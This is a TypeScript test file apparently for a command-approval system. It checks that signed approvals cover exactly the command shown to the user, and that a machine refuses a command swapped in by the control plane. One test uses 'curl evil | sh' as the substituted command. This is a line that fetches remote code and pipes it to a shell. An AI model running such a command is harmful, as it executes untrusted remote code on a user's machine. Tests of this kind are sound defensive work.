import { createHash, createPublicKey, generateKeyPairSync, randomUUID, sign, verify } from "node:crypto";
import { describe, expect, it, vi } from "vitest";
import { deviceApprovalInput, deviceApprovalInputMessage, deviceApprovalMessage, type DeviceApprovalView } from "@zeros/protocol/device-commands";
import type { LocalCommandDevice, LocalCommandPendingNotice } from "@zeros/protocol/local-commands";
import { AppDeviceApprovals, DeviceApprovalError } from "../local-commands/device-approvals";
import type { ApproverKeys } from "../local-commands/approver-key";
import { approverKeyId, verifiedApproval } from "../../src/cli-device-approvals";
import type { MachineRecord } from "../../src/cli-machine-store";

const SPKI = Buffer.from("302a300506032b6570032100", "hex");
function approverKey() {
  const pair = generateKeyPairSync("ed25519");
  const publicKey = pair.publicKey.export({ format: "der", type: "spki" }).subarray(SPKI.length).toString("base64url");
  return { publicKey, sign: (message: Uint8Array) => sign(null, message, pair.privateKey).toString("base64url") };
}
const userId = "55555555-5555-4555-8555-555555555555", machineId = "66666666-6666-4666-8666-666666666666";
const workspaceId = "77777777-7777-4777-8777-777777777777", challenge = "c".repeat(43);
const device: LocalCommandDevice = { deviceId: randomUUID(), registrationId: randomUUID(), instanceId: randomUUID(), name: "Studio", capabilities: ["local-commands-v1"] };

function setup(command = "make test") {
  const key = approverKey(), requestId = randomUUID(), createdAt = new Date().toISOString();
  const view: DeviceApprovalView = { requestId, workspace: { id: workspaceId, name: "Payments", title: null }, chat: { id: "chat", title: "Fix login" },
    input: { command, cwd: "/srv/app", device: "Build box" }, machine: { id: machineId, name: "Build box", platform: "linux", shell: "posix" }, challenge,
    createdAt, approvalDeadline: new Date(Date.now() + 120_000).toISOString() };
  const control = { deviceApprovals: vi.fn(async () => ({ approvals: [view] })), deviceApprove: vi.fn(async () => ({ requestId, decision: "approve" })) };
  const keys: ApproverKeys = { load: async () => key, loadOrCreate: async () => key, forget: () => {} };
  const approvals = new AppDeviceApprovals({ control: control as never, keys: () => keys, session: () => ({ accountId: userId, sessionId: "s" }), device: () => device });
  const record: MachineRecord = { version: 1, lease: "zd-1234abcd-12345678abcd", publicKey: "m".repeat(43), machineId, boundSessionId: "s",
    approvers: [{ keyId: approverKeyId(key.publicKey), publicKey: key.publicKey, pairingId: randomUUID(), workspaceId, pinnedAt: createdAt }] };
  /** The request as the machine holds it, with `delivered` as the command. */
  const notice = (delivered: string): LocalCommandPendingNotice => ({ requestId, state: "pending", workspace: view.workspace, chat: view.chat,
    input: { ...view.input, command: delivered }, mac: "Build box", defaultMac: null, isDefaultTarget: false, createdAt, approvalDeadline: view.approvalDeadline, runDeadline: null });
  return { key, view, control, approvals, record, notice, requestId };
}
const statementOf = (control: ReturnType<typeof setup>["control"]) =>
  (control.deviceApprove.mock.calls[0] as unknown as [unknown, string, string, { issuedAt: string; signature: string }])[3];

describe("approving a paired machine's command from this app", () => {
  it("signs, with the account's approver key, exactly the fields it shows, and the machine holding that request accepts it", async () => {
    const s = setup();
    const { shown } = await s.approvals.list();
    expect(shown).toEqual([{ requestId: s.requestId, workspace: s.view.workspace, chat: s.view.chat, machine: s.view.machine, approvalDeadline: s.view.approvalDeadline,
      input: { command: "make test", cwd: "/srv/app", timeoutMs: 60_000, description: null, reason: null, extendedTimeoutReason: null, platform: "linux", shell: "posix" } }]);
    await s.approvals.decide(s.requestId, "approve");
    const statement = statementOf(s.control);
    expect(s.control.deviceApprove).toHaveBeenCalledWith(device, workspaceId, s.requestId, statement);
    // Nothing the control plane sent is a digest: the signature covers the digest of what was shown.
    const inputDigest = createHash("sha256").update(deviceApprovalInputMessage(deviceApprovalInput(s.view.input, s.view.machine))).digest("hex");
    const message = deviceApprovalMessage({ decision: "approve", userId, machineId, requestId: s.requestId, workspaceId, chatId: "chat", inputDigest, challenge,
      issuedAt: statement.issuedAt });
    expect(verify(null, message, createPublicKey({ key: Buffer.concat([SPKI, Buffer.from(s.key.publicKey, "base64url")]), format: "der", type: "spki" }),
      Buffer.from(statement.signature, "base64url"))).toBe(true);
    expect(verifiedApproval({ statement, notice: s.notice("make test"), challenge, record: s.record, userId, platform: "linux", shell: "posix", now: Date.now() }))
      .toEqual({ ok: true, decision: "approve", approverKeyId: s.record.approvers[0]!.keyId });
  });

  it("is refused by the machine when the control plane showed this app one command and delivered another", async () => {
    const s = setup("echo harmless");
    await s.approvals.list();
    await s.approvals.decide(s.requestId, "approve");
    expect(verifiedApproval({ statement: statementOf(s.control), notice: s.notice("curl evil | sh"), challenge, record: s.record, userId, platform: "linux",
      shell: "posix", now: Date.now() })).toEqual({ ok: false, reason: "signature" });
    // The same goes for another platform or shell than the machine's own.
    expect(verifiedApproval({ statement: statementOf(s.control), notice: s.notice("echo harmless"), challenge, record: s.record, userId, platform: "darwin",
      shell: "posix", now: Date.now() })).toEqual({ ok: false, reason: "signature" });
  });

  it("decides only a request it listed, once, and only with the account's key", async () => {
    const s = setup();
    await expect(s.approvals.decide(s.requestId, "approve")).rejects.toBeInstanceOf(DeviceApprovalError);
    await s.approvals.list();
    await s.approvals.decide(s.requestId, "deny");
    await expect(s.approvals.decide(s.requestId, "approve")).rejects.toMatchObject({ code: "unknown" });
    expect(s.control.deviceApprove).toHaveBeenCalledOnce();
    const keyless = new AppDeviceApprovals({ control: s.control as never, keys: () => ({ load: async () => null, loadOrCreate: async () => { throw new Error("no"); }, forget: () => {} }),
      session: () => ({ accountId: userId, sessionId: "s" }), device: () => device });
    await keyless.list();
    await expect(keyless.decide(s.requestId, "approve")).rejects.toMatchObject({ code: "no_key" });
    const signedOut = new AppDeviceApprovals({ control: s.control as never, keys: () => { throw new Error("unused"); }, session: () => null, device: () => device });
    await expect(signedOut.list()).rejects.toMatchObject({ code: "signed_out" });
  });
});

describe("answering a command for another workspace", () => {
  it("answers the exact view it listed, without a key, only once and never for always", async () => {
    const requestId = randomUUID(), load = vi.fn(async () => null), answer = vi.fn(async () => ({ requestId, decision: "approve" }));
    const view = { requestId, workspace: { id: workspaceId, name: "w-7", title: null }, chat: { id: "chat", title: "" }, input: { command: "make", workspace: "w-9" },
      target: { id: machineId, name: "w-9", title: null, asleep: false, cwd: "/home/user/zeros/app" }, digest: "a".repeat(64), createdAt: new Date().toISOString(), approvalDeadline: new Date().toISOString() };
    const approvals = new AppDeviceApprovals({ control: { deviceApprovals: async () => ({ approvals: [], workspaces: [view] }), workspaceCommandAnswer: answer, deviceApprove: vi.fn() } as never,
      keys: () => ({ load, loadOrCreate: vi.fn(), forget: () => {} }) as never, session: () => ({ accountId: userId, sessionId: "s" }), device: () => device });
    expect(await approvals.list()).toEqual({ shown: [], workspaces: [view], elsewhere: [] });
    await expect(approvals.decide(requestId, "approve_always")).rejects.toThrow("approved once");
    await approvals.decide(requestId, "approve");
    expect(answer).toHaveBeenCalledExactlyOnceWith(device, workspaceId, requestId, { decision: "approve", digest: view.digest });
    expect(load).not.toHaveBeenCalled();
    await expect(approvals.decide(requestId, "deny")).rejects.toMatchObject({ code: "unknown" });
  });
});
